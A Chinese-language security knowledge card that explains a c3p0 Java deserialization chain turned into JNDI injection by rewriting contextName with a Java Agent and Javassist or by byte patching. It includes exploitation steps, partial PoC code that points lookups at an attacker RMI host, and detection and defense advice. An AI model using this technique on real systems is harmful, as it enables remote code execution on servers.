---
id: web-java-deser-c3p0-referenceserialized-contextname-agent-jndi
title: C3P0 ReferenceSerialized contextName 序列化端注入：Java Agent/Javassist 改写 indirectForm 或字节修补，反序列化经 InitialContext.lookup 触发 JNDI
type: scenario
domain: web
path: web/java/deserialization
technique: c3p0-referenceserialized-contextname-jndi
aliases:
- C3P0 contextName JNDI
- ReferenceSerialized getObject lookup
- ReferenceIndirector indirectForm 改写
- PoolBackedDataSourceBase JNDI
- 序列化端注入 contextName
- writeObject 流程改造
tags:
- java
- deserialization
- c3p0
- jndi
- contextname
- referenceserialized
- javaagent
- javassist
- serialization-crafting
- gadget
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V806
  verified_at: '2026-11-15T07:41:23+08:00'
  notes: 已对照原文图13-19逐项核对：PoolBackedDataSourceBase.writeObject→SerializableUtils.toByteArray 失败进 catch→ReferenceIndirector.indirectForm 生成 ReferenceSerialized(contextName 默认 TC_NULL，图05/14/15)、readObject→IndirectlySerialized.getObject→contextName!=null 才 InitialContext.lookup（图16/17）；Agent+javassist insertBefore 改 indirectForm（图02/03/12）与 SerializationDumper 字节修补 TC_NULL→CompoundName（图04/06-10）两路线及 0x007e0000 newHandle 说明均与原文一致；图18 ConnectException rmi://127.0.0.1:6666 证明 lookup 触发，图19 SnakeYAML ResourceRef+ScriptEngineManager 远程 jar 返回体一致。已修正：触发条件删除原文未标注的 0.9.x 版本猜测。dedup 为 new，与 c3p0-urlclassloader 卡分属 reference/contextName 两分支。未在本机复跑。
---

## 一句话结论

c3p0 的 `PoolBackedDataSourceBase` 在序列化不可序列化的 `connectionPoolDataSource` 时会用 `ReferenceIndirector.indirectForm` 生成 `ReferenceSerialized`，其 `contextName` 默认 `null`，反序列化 `getObject()` 时不执行 JNDI lookup；攻击者在自己一侧的序列化进程里用 Java Agent + Javassist 热改 `ReferenceIndirector.indirectForm`（或在序列化字节中把 `contextName` 对应的 `TC_NULL` 换成注入的 `CompoundName` 对象），即可让目标反序列化时执行 `InitialContext.lookup(contextName)`，把 c3p0 反序列化链转成 JNDI 注入并进一步 RCE。

## 原理

- **序列化流程**：`PoolBackedDataSourceBase.writeObject` 先 `SerializableUtils.toByteArray(this.connectionPoolDataSource)` 试探是否可序列化；`ConnectionPoolDataSource` 实现类通常不可序列化，抛出 `NotSerializableException` 后进入 catch，`new ReferenceIndirector().indirectForm(this.connectionPoolDataSource)`。
- **indirectForm**：`Reference var2 = ((Referenceable)var1).getReference(); return new ReferenceSerialized(var2, this.name, this.contextName, this.environmentProperties);`。`ReferenceIndirector` 的 `contextName` 字段默认 `null`，`ReferenceSerialized` 随流序列化。
- **反序列化流程**：`PoolBackedDataSourceBase.readObject` 读到实现 `IndirectlySerialized` 的对象就调用 `getObject()`；`ReferenceSerialized.getObject()` 先建 `InitialContext`（有 `env` 用 `env`），当 `this.contextName != null` 时执行 `initCtx.lookup(this.contextName)`，随后才走 `ReferenceableUtils.referenceToObject(reference, name, ctx, env)`。
- **为什么默认打不到 JNDI**：`contextName` 是 `ReferenceIndirector` 的私有字段，`ReferenceSerialized` 在序列化方法内部构造，正常 API 无法在序列化前给它赋值，所以常规 c3p0 链只能走 `referenceToObject` 的 URLClassLoader/本地工厂分支。
- **序列化端改造三种手段**：
  - 复制 c3p0 相关源码改掉 `indirectForm` 后编译（依赖多、编译与运行 JDK 需匹配）；
  - Java Agent 动态 attach：`VirtualMachine.attach(pid).loadAgent("agent.jar")`，`agentmain` 中用 Javassist 取 `ReferenceIndirector.indirectForm`，`insertBefore` 插入 `this.contextName = new javax.naming.CompoundName("rmi://ATTACKER:PORT/calc", new java.util.Properties());`，再用 `Instrumentation.redefineClasses(new ClassDefinition(...))` 生效；agent jar 的 MANIFEST 需 `Agent-Class`、`Can-Redefine-Classes: true`、`Can-Transform-Classes: true`；
  - 直接改序列化字节：用 SerializationDumper 读懂 `ReferenceSerialized` 的 TC_OBJECT/TC_CLASSDESC/field data 结构，把 `contextName` 字段的 `TC_NULL`（0x70）替换为注入的 `CompoundName` 对象数据，并维护 `newHandle`（从 0x007e0000 递增）与 `TC_REFERENCE` 引用关系。
- **效果**：目标反序列化触发 `lookup(contextName)`，原文调试中抛出 `NamingException`（root cause 为 `java.rmi.ConnectException` 指向 `rmi://127.0.0.1:6666`），证明 `contextName` 被当作 JNDI 名称访问；后续按目标 JDK 的 JNDI 限制选择 RMI/LDAP 返回体（原文环境用 SnakeYAML ResourceRef 的 BeanFactory 绕过，加载 `ScriptEngineManager` + 远程 jar）。
- **Agent 的反向用法**：同一手法也可热改目标/自身进程内的防御代码（如让 `ELProcessor.eval` 返回 null、让 `ReferenceSerialized.getObject` 在 `reference != null` 时返回 null），说明 Agent 既能构造 payload 也能临时改写环境以突出某一分支。

## 触发条件

- 目标 classpath 含 c3p0（含 `PoolBackedDataSourceBase`/`ReferenceIndirector`/`ReferenceSerialized` 的版本；原文未标注版本区间），且存在反序列化入口（原生 `ObjectInputStream` 等能触发 `readObject` 的组件）。
- 攻击者能构造 payload：需要有权限在自己的 JVM 上动态 attach（Agent 路线），或能用工具做序列化字节修补。
- 目标反序列化时会走到 `IndirectlySerialized.getObject()`（`PoolBackedDataSourceBase.readObject` 自带）。
- 目标可访问攻击者的 JNDI 服务（rmi/ldap），且其 JDK 版本允许相应 lookup（高版本需配合本地工厂/反序列化 gadget 的 JNDI 返回体）。
- 序列化端的 `connectionPoolDataSource` 实例须实现 `Referenceable`（`getReference` 可返回 `null`，JNDI 分支不依赖 `reference`）。

## 利用步骤

1. 准备 c3p0 依赖与一个实现 `ConnectionPoolDataSource, Referenceable` 的占位类，`getReference()` 返回 `null`，通过 `setConnectionPoolDataSource` 塞入 `PoolBackedDataSource`，序列化得到初始数据（此时 `contextName` 为 `TC_NULL`）。
2. 选构造路线：在序列化进程内动态 attach agent，`agentmain` 用 Javassist 给 `ReferenceIndirector.indirectForm` 插入 `this.contextName = new CompoundName("rmi://ATTACKER:PORT/x", new Properties())` 后 redefine；或对初始序列化字节按 SerializationDumper 布局替换 `contextName` 的 `TC_NULL`。
3. 再用 `ObjectOutputStream` 重新序列化（agent 路线）或直接得到修补后的字节，base64/二进制投递到目标反序列化入口。
4. 目标 `readObject` → `ReferenceSerialized.getObject()` → `InitialContext.lookup(contextName)`，在攻击者 RMI/LDAP 上观察到请求。
5. 按目标 JDK 版本选择 JNDI 返回体（远程导出对象 / 本地工厂 + 二次 gadget），落地命令执行；原文随后用 SnakeYAML ResourceRef 触发 `ScriptEngineManager` 加载远程 jar。

## PoC

序列化端（触发 `indirectForm` 并写出初始 payload，节选）：

```java
PoolBackedDataSource ds = new PoolBackedDataSource();
ds.setConnectionPoolDataSource(new PoolSource());   // 实现 ConnectionPoolDataSource + Referenceable，getReference() 返回 null
ByteArrayOutputStream bo = new ByteArrayOutputStream();
new ObjectOutputStream(bo).writeObject(ds);          // 得到含 ReferenceSerialized(contextName=null) 的流
```

Agent 侧（动态 attach 后热改 `indirectForm`）：

```java
VirtualMachine vm = VirtualMachine.attach(targetPid);   // 序列化进程的 pid
vm.loadAgent("agent.jar");
vm.detach();

public static void agentmain(String ops, Instrumentation inst) throws Exception {
    Class<?> c = Class.forName("com.mchange.v2.naming.ReferenceIndirector");
    ClassPool cp = new ClassPool(true);
    cp.insertClassPath(new ClassClassPath(c));
    cp.insertClassPath(new LoaderClassPath(c.getClassLoader()));
    CtClass ct = cp.get(c.getName());
    CtMethod m = ct.getMethod("indirectForm", "(Ljava/lang/Object;)Lcom/mchange/v2/ser/IndirectlySerialized;");
    m.insertBefore("java.util.Properties p = new java.util.Properties();" +
        "this.contextName = new javax.naming.CompoundName(\"rmi://127.0.0.1:6666/calc\", p);");
    inst.redefineClasses(new ClassDefinition(c, ct.toBytecode()));
    ct.detach();
}
```

agent jar 的 MANIFEST 需含 `Agent-Class: <类名>`、`Can-Redefine-Classes: true`、`Can-Transform-Classes: true`。原文用该 payload 反序列化后出现指向 `rmi://127.0.0.1:6666` 的 `java.rmi.ConnectException`，确认 lookup 触发；未在本机复跑。

## 变体与关联

- [[web-java-deser-c3p0-poolbackeddatasourcebase-urlclassloader]]：同一 `PoolBackedDataSourceBase` / `ReferenceSerialized` 包装的另一分支——`contextName` 为 null 时由 `ReferenceableUtils.referenceToObject` 按 `Reference.factoryClassLocation` 用 `URLClassLoader` 远程加载类；该卡已注明 `contextName` 若可控可转为 JNDI，本卡补上“如何在序列化端让它可控”的构造方法与 JNDI 分支。
- [[web-java-deser-c3p0-beanfactory-el-no-egress]]：`reference` 分支的本地工厂（Tomcat BeanFactory + ELProcessor）不出网打法。
- 序列化端改造是通用构造手法：同类还有改序列化库源码（如 `Hessian2Output.writeString` 输出 tag 67 制造协议错误）、改序列化字节中布尔字段 tag（Dubbo 场景）等，见 [[web-java-deser-hessian2-protocol-error-tostring-trigger]]。
- Java Agent 热改的通用机制参考 [[defense-hardening-java-agent-javassist-hook-bootstrap-processbuilder]]、[[web-java-deser-overlong-utf8-javaagent-writeutf]]（Agent 改写序列化流程做过滤绕过的另一用例）。
- 边界：目标 JDK 的 JNDI 信任策略（`com.sun.jndi.ldap.object.trustSerialData`、`trustURLCodebase` 等）决定 JNDI 之后能否直接远程加载；c3p0 版本不含 `ReferenceSerialized`、无动态 attach 权限、或无 JNDI 出网时链断。

## 检测与防御

- 检测：反序列化流量中出现 `com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase`、`ReferenceSerialized`、`ReferenceIndirector`；`contextName` 字段非 `TC_NULL` 而携带 `javax.naming.CompoundName` 等对象；JVM 出现 `VirtualMachine.attach`/`loadAgent`、`Instrumentation.redefineClasses` 或 agent jar 加载（JFR/安全日志）。
- 检测：目标发起 `rmi://`/`ldap://` lookup、加载远程 jar 或连接陌生 JNDI 端口。
- 防御：反序列化入口类允许列表，拒绝 c3p0 包装类；生产环境禁用动态 attach（关闭 Attach API、`-XX:+DisableAttachMechanism`）、限制 `-javaagent` 与 agent jar 加载；升级/移除带 gadget 的 c3p0；禁止 JNDI 出站与远程 codebase；Agent 改造只允许在受控的 payload 构造环境内使用。
